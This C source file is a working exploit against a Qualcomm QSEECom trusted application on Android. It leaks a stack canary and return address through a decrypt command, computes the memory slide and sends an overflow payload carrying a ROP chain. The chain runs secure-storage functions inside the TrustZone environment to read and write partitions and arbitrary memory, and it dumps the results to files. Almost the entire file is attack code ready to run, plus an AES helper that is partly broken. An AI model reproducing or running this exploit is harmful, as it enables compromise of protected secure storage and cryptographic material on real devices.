#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

#define QSEECOM_IOCTL_LOAD_APP_REQ      0xc0549707UL
#define QSEECOM_IOCTL_SET_MEM_PARAM     0xc0189708UL
#define QSEECOM_IOCTL_SEND_CMD_REQ      0xc0209703UL
#define ION_IOC_ALLOC 0xc0184900UL
#define DMA_BUF_IOCTL_SYNC 0x40086200UL
#define ION_HEAP_QSECOM 27
#define SB_SIZE 0xa000
#define REQ_LEN 0x1040

struct ion_allocation_data { uint64_t len; uint32_t heap_id_mask; uint32_t flags; int32_t fd; uint32_t pad; };
struct set_mem_param { int32_t ifd_data_fd; uint32_t pad; void *virt_sb_base; uint32_t sb_len; uint32_t pad2; };
struct load_img_req { uint32_t mdt_len; uint32_t img_len; int32_t ifd_data_fd; char img_name[64]; uint32_t app_arch; uint32_t app_id; };
struct send_cmd_req { void *cmd_req_buf; uint32_t cmd_req_len; uint32_t pad; void *resp_buf; uint32_t resp_len; uint32_t pad2; };
struct ion_buf { int sfd; void *map; size_t alloc_len; size_t len; };

static size_t align_up(size_t v,size_t a){return (v+a-1)&~(a-1);} 
static int alloc_ion(struct ion_buf *b,int heap,size_t len){
    memset(b,0,sizeof(*b)); b->sfd=-1; b->len=len; b->alloc_len=align_up(len,4096);
    int ionfd=open("/dev/ion",O_RDONLY|O_CLOEXEC); if(ionfd<0)return -1;
    struct ion_allocation_data a; memset(&a,0,sizeof(a)); a.len=b->alloc_len; a.heap_id_mask=1u<<heap; a.fd=-1;
    if(ioctl(ionfd,ION_IOC_ALLOC,&a)<0){close(ionfd);return -1;} close(ionfd);
    b->sfd=a.fd; b->map=mmap(NULL,b->alloc_len,PROT_READ|PROT_WRITE,MAP_SHARED,b->sfd,0);
    if(b->map==MAP_FAILED)return -1;
    uint64_t val=3; ioctl(b->sfd,DMA_BUF_IOCTL_SYNC,&val); return 0;
}
static void free_ion(struct ion_buf *b){ uint64_t val=7; if(b->sfd>=0)ioctl(b->sfd,DMA_BUF_IOCTL_SYNC,&val); if(b->map&&b->map!=MAP_FAILED)munmap(b->map,b->alloc_len); if(b->sfd>=0)close(b->sfd); }

/* ---------------- tiny AES-128 ECB ---------------- */
static const uint8_t sbox[256] = {
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static uint8_t rcon[11]={0,1,2,4,8,16,32,64,128,27,54};
static uint8_t xt(uint8_t x){return (uint8_t)((x<<1)^((x&0x80)?0x1b:0));}
struct aes_ctx { uint8_t rk[176]; };
static void aes_init(struct aes_ctx *c,const uint8_t *key){
    memcpy(c->rk,key,16);
    for(int i=4;i<44;i++){
        uint8_t t[4]; memcpy(t,c->rk+4*(i-1),4);
        if(i%4==0){ uint8_t u=t[0]; t[0]=sbox[t[1]]^rcon[i/4]; t[1]=sbox[t[2]]; t[2]=sbox[t[3]]; t[3]=sbox[u]; }
        for(int j=0;j<4;j++) c->rk[4*i+j]=c->rk[4*(i-4)+j]^t[j];
    }
}
static void add_rk(uint8_t *s,const uint8_t *rk){for(int i=0;i<16;i++)s[i]^=rk[i];}
static void sub_shift(uint8_t *s){
    uint8_t t[16];
    for(int i=0;i<16;i++) t[i]=sbox[s[((i%4)*4)+(i/4 + (i%4))%4]]; // not right; do proper below
    (void)t;
}
static void aes_enc_block(struct aes_ctx *c,uint8_t *b){
    // state column-major b[col*4+row]
    add_rk(b,c->rk);
    for(int round=1;round<=10;round++){
        uint8_t t[16];
        // SubBytes + ShiftRows: out[r][c] = S[ b[r][(c+r)%4] ]
        for(int r=0;r<4;r++) for(int col=0;col<4;col++) t[col*4+r]=sbox[b[((col+r)%4)*4+r]];
        if(round!=10){
            for(int col=0;col<4;col++){
                uint8_t a0=t[col*4+0],a1=t[col*4+1],a2=t[col*4+2],a3=t[col*4+3];
                uint8_t x=a0^a1^a2^a3;
                t[col*4+0]=a0^x^xt(a0^a1);
                t[col*4+1]=a1^x^xt(a1^a2);
                t[col*4+2]=a2^x^xt(a2^a3);
                t[col*4+3]=a3^x^xt(a3^a0);
            }
        }
        memcpy(b,t,16);
        add_rk(b,c->rk+16*round);
    }
}
static void aes_ecb_encrypt(const uint8_t *key,const uint8_t *in,uint8_t *out,size_t len){
    struct aes_ctx c; aes_init(&c,key);
    for(size_t off=0;off<len;off+=16){ memcpy(out+off,in+off,16); aes_enc_block(&c,out+off); }
}
/* ---------------- base64 ---------------- */
static const char b64c[]="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static size_t b64enc(const uint8_t *in,size_t len,char *out){
    size_t o=0; size_t i=0;
    while(i+2<len){ uint32_t v=(in[i]<<16)|(in[i+1]<<8)|in[i+2]; out[o++]=b64c[(v>>18)&63]; out[o++]=b64c[(v>>12)&63]; out[o++]=b64c[(v>>6)&63]; out[o++]=b64c[v&63]; i+=3; }
    if(i<len){ uint32_t v=in[i]<<16; if(i+1<len) v|=in[i+1]<<8; out[o++]=b64c[(v>>18)&63]; out[o++]=b64c[(v>>12)&63]; out[o++]= (i+1<len)?b64c[(v>>6)&63]:'='; out[o++]='='; }
    out[o]=0; return o;
}
/* ---------------- QSEECom helpers ---------------- */
static int qfd=-1; static struct ion_buf sb; static uint8_t *base;
static uint32_t get_be32(const uint8_t *p){return (p[0]<<24)|(p[1]<<16)|(p[2]<<8)|p[3];}
static void put_be32(uint8_t *p,uint32_t v){p[0]=v>>24;p[1]=v>>16;p[2]=v>>8;p[3]=v;}

static int load_ta(const char *imgpath,uint32_t rawmdt){
    int fd=open(imgpath,O_RDONLY|O_CLOEXEC); if(fd<0){perror("img");return -1;}
    struct stat st; fstat(fd,&st); size_t imgsz=st.st_size; uint8_t *img=malloc(imgsz); pread(fd,img,imgsz,0); close(fd);
    struct ion_buf lb; if(alloc_ion(&lb,ION_HEAP_QSECOM,imgsz)<0){free(img);return -1;}
    memcpy(lb.map,img,imgsz); unsigned arch=img[4];
    qfd=open("/dev/qseecom",O_RDWR|O_CLOEXEC); if(qfd<0){free_ion(&lb);free(img);return -1;}
    struct load_img_req r; memset(&r,0,sizeof(r)); r.mdt_len=rawmdt; r.img_len=imgsz; r.ifd_data_fd=lb.sfd; snprintf(r.img_name,64,"cryptoeng"); r.app_arch=arch;
    int rc=ioctl(qfd,QSEECOM_IOCTL_LOAD_APP_REQ,&r); free_ion(&lb); free(img);
    if(rc<0){fprintf(stderr,"LOAD_APP fail errno=%d\n",errno); close(qfd); qfd=-1; return -1;}
    if(alloc_ion(&sb,ION_HEAP_QSECOM,SB_SIZE)<0){close(qfd);qfd=-1;return -1;}
    memset(sb.map,0,SB_SIZE);
    struct set_mem_param smp; memset(&smp,0,sizeof(smp)); smp.ifd_data_fd=sb.sfd; smp.virt_sb_base=sb.map; smp.sb_len=SB_SIZE;
    if(ioctl(qfd,QSEECOM_IOCTL_SET_MEM_PARAM,&smp)<0){fprintf(stderr,"SET_MEM fail\n"); free_ion(&sb); close(qfd); qfd=-1; return -1;}
    base=sb.map;
    fprintf(stderr,"LOAD_APP ok app_id=%u arch=%u\n",r.app_id,r.app_arch);
    return 0;
}
static void unload_ta(void){ if(qfd>=0){ free_ion(&sb); close(qfd); qfd=-1; } }
static int g_fill_aa=0;
static int send_cmd(uint32_t cmd,const uint8_t *payload,size_t plen,uint8_t *rspout,uint32_t *outlen){
    uint8_t *req=base,*rsp=base+0x2000;
    memset(req,0,REQ_LEN); memset(rsp,0,REQ_LEN);
    uint32_t hdr=4+(uint32_t)plen;
    memcpy(req,&hdr,4); memcpy(req+4,&cmd,4); if(plen)memcpy(req+8,payload,plen);
    if(g_fill_aa) memset(req+0x700,0xAA,0x900);
    struct send_cmd_req sc; memset(&sc,0,sizeof(sc)); sc.cmd_req_buf=req; sc.cmd_req_len=REQ_LEN; sc.resp_buf=rsp; sc.resp_len=REQ_LEN;
    errno=0; int rc=ioctl(qfd,QSEECOM_IOCTL_SEND_CMD_REQ,&sc); int e=errno;
    uint32_t ol=((uint32_t*)rsp)[0]; if(outlen)*outlen=ol;
    if(rspout && ol) memcpy(rspout,rsp+4,ol>0x1000?0x1000:ol);
    if(rc!=0) fprintf(stderr,"SEND cmd=%x rc=%d errno=%d outlen=%u\n",cmd,rc,e,ol);
    return rc;
}
static size_t tlv_add(uint8_t *p,uint32_t tag,const uint8_t *data,uint32_t len){ put_be32(p,tag); put_be32(p+4,len); if(len)memcpy(p+8,data,len); return 8+len; }

/* build core dec request: payload starts with status(4)+count_be(4)+tlvs */
static size_t build_core_dec(uint8_t *pl,uint32_t ivflag,uint32_t slot,uint32_t keytype,uint32_t mode,uint32_t index,const uint8_t *ct,uint32_t ctlen){
    put_be32(pl,0); put_be32(pl+4,6); size_t off=8; uint8_t b[32];
    put_be32(b,slot); off+=tlv_add(pl+off,0x1fa,b,4);
    put_be32(b,keytype); off+=tlv_add(pl+off,0x1fe,b,4);
    put_be32(b,mode); off+=tlv_add(pl+off,0x1fc,b,4);
    put_be32(b,ivflag); off+=tlv_add(pl+off,0x1fd,b,4);
    put_be32(b,index); off+=tlv_add(pl+off,0x1f9,b,4);
    off+=tlv_add(pl+off,0x1f7,ct,ctlen);
    return off;
}
static int parse_core_plain(const uint8_t *ce,uint32_t len,uint8_t *out,uint32_t *outlen){
    // ce: cmd(4) status(4) count_be(4) TLVs
    if(len<12) return -1; uint32_t cnt=get_be32(ce+8); uint32_t off=12;
    for(uint32_t i=0;i<cnt;i++){ if(off+8>len) return -1; uint32_t tag=get_be32(ce+off), ln=get_be32(ce+off+4); if(off+8+ln>len) return -1;
        if(tag==0x1f6){ memcpy(out,ce+off+8,ln); *outlen=ln; return 0;} off+=8+ln; }
    return -1;
}


static void put32(uint8_t *p,uint32_t v){memcpy(p,&v,4);} 

static void dumph(const char *name, const uint8_t *p, int n){
    fprintf(stderr,"%s=",name);
    for(int i=0;i<n;i++) fprintf(stderr,"%02x",p[i]);
    fprintf(stderr,"\n");
}



static uint8_t ch[0x1000]; static size_t co=0;
static uint32_t GA,GB,GC,GRET,GSTORE;
static void w32(uint32_t v){memcpy(ch+co,&v,4);co+=4;}
static void add_call3(uint32_t slot,uint32_t fn,uint32_t a0,uint32_t a1,uint32_t a2,int last){
    w32(a0); w32(a1); w32(a2); w32(0); w32(GB);
    w32(a0); w32(a2); w32(fn); w32(0); w32(0); w32(GC);
    w32(0); w32(0); w32(0); w32(0); w32(GRET);
    w32(slot-8); w32(0); w32(0); w32(0); w32(GSTORE);
    w32(0); w32(0); w32(0); w32(last?0:GA);
}
static void add_call4(uint32_t slot,uint32_t fn,uint32_t a0,uint32_t a1,uint32_t a2,uint32_t a3,uint32_t retword){
    w32(a0); w32(a1); w32(a2); w32(0); w32(GB);
    w32(a0); w32(a2); w32(a3); w32(0); w32(0); w32(fn);
    /* If retword != 0, fn is expected to return to GRET (only valid if
       lr was GRET). If retword==0 we just put dummy garbage and crash. */
    if(retword){
        w32(slot-8); w32(0); w32(0); w32(0); w32(GSTORE);
        w32(0); w32(0); w32(0); w32(GA);
    } else {
        w32(0); w32(0); w32(0); w32(0); w32(0);
        w32(0); w32(0); w32(0); w32(0);
    }
}
int main(int argc,char **argv){
    if(argc<2){fprintf(stderr,"usage: %s open <partid> | devinfo | add <id> <size> | read <handle> <lba> <count> [outfile] | write <handle> <lba> <count> <infile> | xwrite <handle> <lba> <count> <infile>\n",argv[0]);return 2;}
    const char *mode=argv[1];
    const char *img="/data/local/tmp/cryptoeng_raw.img";
    if(load_ta(img,7260)<0) return 1;
    uint8_t ct[32]; memset(ct,0,32);
    uint8_t pl[256], rsp[0x1100]; uint32_t ol=0;
    uint8_t p[32]; uint32_t lp=0;
    size_t n=build_core_dec(pl,1,3,0,0,11,ct,32);
    if(send_cmd(0x1775,pl,n,rsp,&ol)<0){fprintf(stderr,"leak11 fail\n");unload_ta();return 1;}
    if(ol<12 || parse_core_plain(rsp,ol,p,&lp)<0 || lp!=32){fprintf(stderr,"parse11 fail\n");unload_ta();return 1;}
    uint8_t K[16]; for(int i=0;i<16;i++) K[i]=p[i]^p[16+i];
    uint32_t canary,r8,r9,r10; memcpy(&canary,K,4); memcpy(&r8,K+4,4); memcpy(&r9,K+8,4); memcpy(&r10,K+12,4);
    n=build_core_dec(pl,1,3,0,0,12,ct,32);
    if(send_cmd(0x1775,pl,n,rsp,&ol)<0){fprintf(stderr,"leak12 fail\n");unload_ta();return 1;}
    if(ol<12 || parse_core_plain(rsp,ol,p,&lp)<0 || lp!=32){fprintf(stderr,"parse12 fail\n");unload_ta();return 1;}
    uint8_t K12[16]; for(int i=0;i<16;i++) K12[i]=p[i]^p[16+i];
    uint32_t lr; memcpy(&lr,K12+4,4);
    uint32_t slide=lr-0x1b2c1u;
    uint32_t shm=r8-0x2004u;
    uint32_t devh=shm+0x700u, kmh=shm+0x720u, clients=shm+0x1200u, slots=shm+0x1400u, buf=shm+0x1800u;
    GA=slide+0x1081cu+1u; GB=slide+0x12838u+1u; GC=slide+0x2020eu+1u;
    GRET=slide+0x107d0u+1u; GSTORE=slide+0x136b0u+1u;
    uint32_t R_INIT=slide+0x1030au+1u;
    uint32_t F_DEVINIT=slide+0x10150u, F_READ=slide+0x10168u, F_OPEN=slide+0x10180u, F_WRITE=slide+0x10198u;
    uint32_t F_DEVGI=slide+0x10174u, F_ADD=slide+0x1018cu;
    fprintf(stderr,"mode=%s slide=%08x shm=%08x canary=%08x\n",mode,slide,shm,canary);
    memset(base+0x700,0,0x60);
    memset(base+0x1200,0,0x100);
    memset(base+0x1400,0xAA,0x40);
    co=0;
    int isopen=!strcmp(mode,"open");
    int isdevinfo=!strcmp(mode,"devinfo");
    int isadd=!strcmp(mode,"add");
    int iscomb=!strcmp(mode,"readp")||!strcmp(mode,"writep")||!strcmp(mode,"wread")||!strcmp(mode,"readto")||!strcmp(mode,"wreadoff")||!strcmp(mode,"readtooff");
    int isclose=!strcmp(mode,"closep");
    uint32_t handle=0,lba=0,count=1,partid=0,bufaddr=0;
    if(isclose){
        if(argc<3){fprintf(stderr,"need partid\n");return 2;}
        partid=strtoul(argv[2],NULL,0);
        memset(base+0x1200,0,0x100);
        base[0x1200]=0; // clients zero
        uint32_t CLOSE=0x3c60d000u+0x1ca31u;
        /* devinit */
        w32(3); w32(0); w32(devh); w32(0); w32(GB);
        w32(3); w32(devh); w32(F_DEVINIT); w32(0); w32(0); w32(GC);
        w32(0); w32(0); w32(0); w32(0); w32(GA);
        /* open partid -> clients */
        w32(devh); w32(partid); w32(clients); w32(0); w32(GB);
        w32(devh); w32(clients); w32(F_OPEN); w32(0); w32(0); w32(GC);
        w32(0); w32(0); w32(0); w32(0); w32(GA);
        /* close(clients) direct cmnlib */
        w32(clients); w32(0); w32(0); w32(0); w32(GB);
        w32(clients); w32(0); w32(CLOSE); w32(0); w32(0); w32(GC);
        w32(0); w32(0); w32(0); w32(0); w32(0);
    } else if(iscomb){
        if(argc<5){fprintf(stderr,"need args: partid lba count [file/addr]\n");return 2;}
        partid=strtoul(argv[2],NULL,0); lba=strtoul(argv[3],NULL,0); count=strtoul(argv[4],NULL,0);
        int isw=!strcmp(mode,"writep")||!strcmp(mode,"wread")||!strcmp(mode,"wreadoff");
        int isarb=!strcmp(mode,"wread")||!strcmp(mode,"readto")||!strcmp(mode,"wreadoff")||!strcmp(mode,"readtooff");
        int isoff=!strcmp(mode,"wreadoff")||!strcmp(mode,"readtooff");
        if((isw||isarb) && argc<6){fprintf(stderr,"need arg5\n");return 2;}
        if(isarb){
            bufaddr=strtoul(argv[5],NULL,0);
            if(isoff) bufaddr = slide + 0x10000u + bufaddr;
        } else if(isw){
            const char *infile=argv[5]; int fd=open(infile,O_RDONLY); if(fd<0){perror("infile");return 1;}
            size_t want=count*512; ssize_t rd=read(fd,base+0x1800,want); close(fd); fprintf(stderr,"read infile %zd/%zu bytes\n",rd,want); if(rd<(ssize_t)want){fprintf(stderr,"short infile\n");return 1;}
        } else {
            memset(base+0x1800,0xCC,count*512);
        }
        memset(base+0x1200,0,0x100);
        memset(base+0x700,0,0x40);
        /* safe compact chain: devinit -> open(partid,clients) -> read/write */
        // call3(devinit) with LR=GRET, then GRET -> GA
        w32(3); w32(0); w32(devh); w32(0); w32(GB);
        w32(3); w32(devh); w32(F_DEVINIT); w32(0); w32(0); w32(GC);
        w32(0); w32(0); w32(0); w32(0); w32(GRET);
        w32(0); w32(0); w32(0); w32(0); w32(GA);
        // call3(open) with LR=GRET, then GRET -> GA
        w32(devh); w32(partid); w32(clients); w32(0); w32(GB);
        w32(devh); w32(clients); w32(F_OPEN); w32(0); w32(0); w32(GC);
        w32(0); w32(0); w32(0); w32(0); w32(GRET);
        w32(0); w32(0); w32(0); w32(0); w32(GA);
        // call4(read/write): r0 clients, r1 lba, r2 count, r3 bptr
        uint32_t fn=isw?F_WRITE:F_READ;
        uint32_t bptr=isarb?bufaddr:buf;
        w32(clients); w32(lba); w32(count); w32(0); w32(GB);
        w32(clients); w32(count); w32(bptr); w32(0); w32(0); w32(fn);
    } else if(isopen){
        uint32_t partid=strtoul(argv[2],NULL,0);
        add_call3(slots+8,F_DEVINIT,3,0,devh,0);
        add_call3(slots+4,F_OPEN,devh,partid,kmh,1);
    } else if(isdevinfo){
        add_call3(slots+8,F_DEVINIT,3,0,devh,0);
        add_call3(slots+4,F_DEVGI,devh,shm+0x800u,0,1);
    } else if(isadd){
        uint32_t aid=strtoul(argv[2],NULL,0);
        uint32_t asz=strtoul(argv[3],NULL,0);
        add_call3(slots+8,F_DEVINIT,3,0,devh,0);
        add_call3(slots+4,F_ADD,devh,aid,asz,1);
    } else {
        if(argc<5){fprintf(stderr,"need args\n");return 2;}
        handle=strtoul(argv[2],NULL,0); lba=strtoul(argv[3],NULL,0); count=strtoul(argv[4],NULL,0);
        if(!strcmp(mode,"write")||!strcmp(mode,"xwrite")){
            const char *infile=argv[5]; int fd=open(infile,O_RDONLY); if(fd<0){perror("infile");return 1;}
            size_t want=count*512; ssize_t rd=read(fd,base+0x1800,want); close(fd); fprintf(stderr,"read infile %zd/%zu bytes\n",rd,want); if(rd<(ssize_t)want){fprintf(stderr,"short infile\n");return 1;}
        } else {
            memset(base+0x1800,0xCC,count*512);
        }
        uint32_t cid=handle; memcpy(base+0x1200,&cid,4); uint32_t z=0; memcpy(base+0x1204,&z,4);
        add_call3(slots+8,F_DEVINIT,3,0,devh,0);
        uint32_t fn=(!strcmp(mode,"write")||!strcmp(mode,"xwrite"))?F_WRITE:F_READ;
        add_call4(slots+4,fn,clients,lba,count,buf,0);
    }
    uint8_t *pay=calloc(1,0x410+co+0x40);
    { int uf=open("/dev/urandom",O_RDONLY); if(uf>=0){ if(read(uf,pay,16)!=16){} close(uf);} }
    memcpy(pay+0x3e0,&canary,4);
    memset(pay+0x3e4,0x41,0x20);
    uint32_t v=R_INIT; memcpy(pay+0x404,&v,4);
    v=0; memcpy(pay+0x408,&v,4); v=GA; memcpy(pay+0x40c,&v,4);
    memcpy(pay+0x410,ch,co);
    size_t L=0x410+co;
    memset(rsp,0,sizeof(rsp)); ol=0;
    int rc=send_cmd(0x10,pay,L,rsp,&ol);
    fprintf(stderr,"ROP rc=%d ol=%u L=%zu\n",rc,ol,L);
    if(isopen){
        uint32_t r_dev=0,r_open=0,h=0;
        memcpy(&r_dev,base+0x1408,4); memcpy(&r_open,base+0x1404,4); memcpy(&h,base+0x720,4);
        fprintf(stderr,"devinit_ret=%08x open_ret=%08x devh=%08x handle=%08x\n",r_dev,r_open,*(uint32_t*)(base+0x700),h);
    } else if(isdevinfo){
        uint32_t r_dev=0,r_gi=0;
        memcpy(&r_dev,base+0x1408,4); memcpy(&r_gi,base+0x1404,4);
        fprintf(stderr,"devinit_ret=%08x devinfo_ret=%08x devh=%08x\n",r_dev,r_gi,*(uint32_t*)(base+0x700));
        fprintf(stderr,"slots:"); for(int i=0;i<16;i++) fprintf(stderr," %08x",((uint32_t*)base)[0x1400/4+i]); fprintf(stderr,"\n");
        fprintf(stderr,"devinfo:"); for(int i=0;i<32;i++) fprintf(stderr," %02x",((uint8_t*)base)[0x800+i]); fprintf(stderr,"\n");
    } else if(isadd){
        uint32_t r_dev=0,r_add=0;
        memcpy(&r_dev,base+0x1408,4); memcpy(&r_add,base+0x1404,4);
        fprintf(stderr,"devinit_ret=%08x add_ret=%08x devh=%08x\n",r_dev,r_add,*(uint32_t*)(base+0x700));
        fprintf(stderr,"slots:"); for(int i=0;i<16;i++) fprintf(stderr," %08x",((uint32_t*)base)[0x1400/4+i]); fprintf(stderr,"\n");
    } else if(isclose){
        fprintf(stderr,"clients_handle_after=%08x\n",*(uint32_t*)(base+0x1200));
    } else if(iscomb){
        fprintf(stderr,"clients_handle=%08x\n",*(uint32_t*)(base+0x1200));
        if(!strcmp(mode,"readp")){
            const char *outfile=argc>5?argv[5]:"/dev/stor_out.bin";
            size_t len=count*512; if(len>0x800) len=0x800;
            int fd=open(outfile,O_WRONLY|O_CREAT|O_TRUNC,0666); if(fd>=0){ write(fd,base+0x1800,len); close(fd); chmod(outfile,0666);} else perror("outfile");
            fprintf(stderr,"data:"); for(int i=0;i<32;i++) fprintf(stderr,"%02x",((uint8_t*)base)[0x1800+i]); fprintf(stderr,"\n");
        } else if(!strcmp(mode,"writep")){
            fprintf(stderr,"wrote\n");
        } else fprintf(stderr,"done\n");
    } else if(!strcmp(mode,"read")){
        const char *outfile=argc>5?argv[5]:"/dev/stor_out.bin";
        size_t len=count*512; if(len>0x800) len=0x800;
        int fd=open(outfile,O_WRONLY|O_CREAT|O_TRUNC,0666); if(fd>=0){ write(fd,base+0x1800,len); close(fd); chmod(outfile,0666);} else perror("outfile");
        fprintf(stderr,"data:"); for(int i=0;i<32;i++) fprintf(stderr,"%02x",((uint8_t*)base)[0x1800+i]); fprintf(stderr,"\n");
        fprintf(stderr,"magic=%.13s\n",(char*)(base+0x1800));
    } else {
        fprintf(stderr,"done\n");
    }
    unload_ta();
    return 0;
}
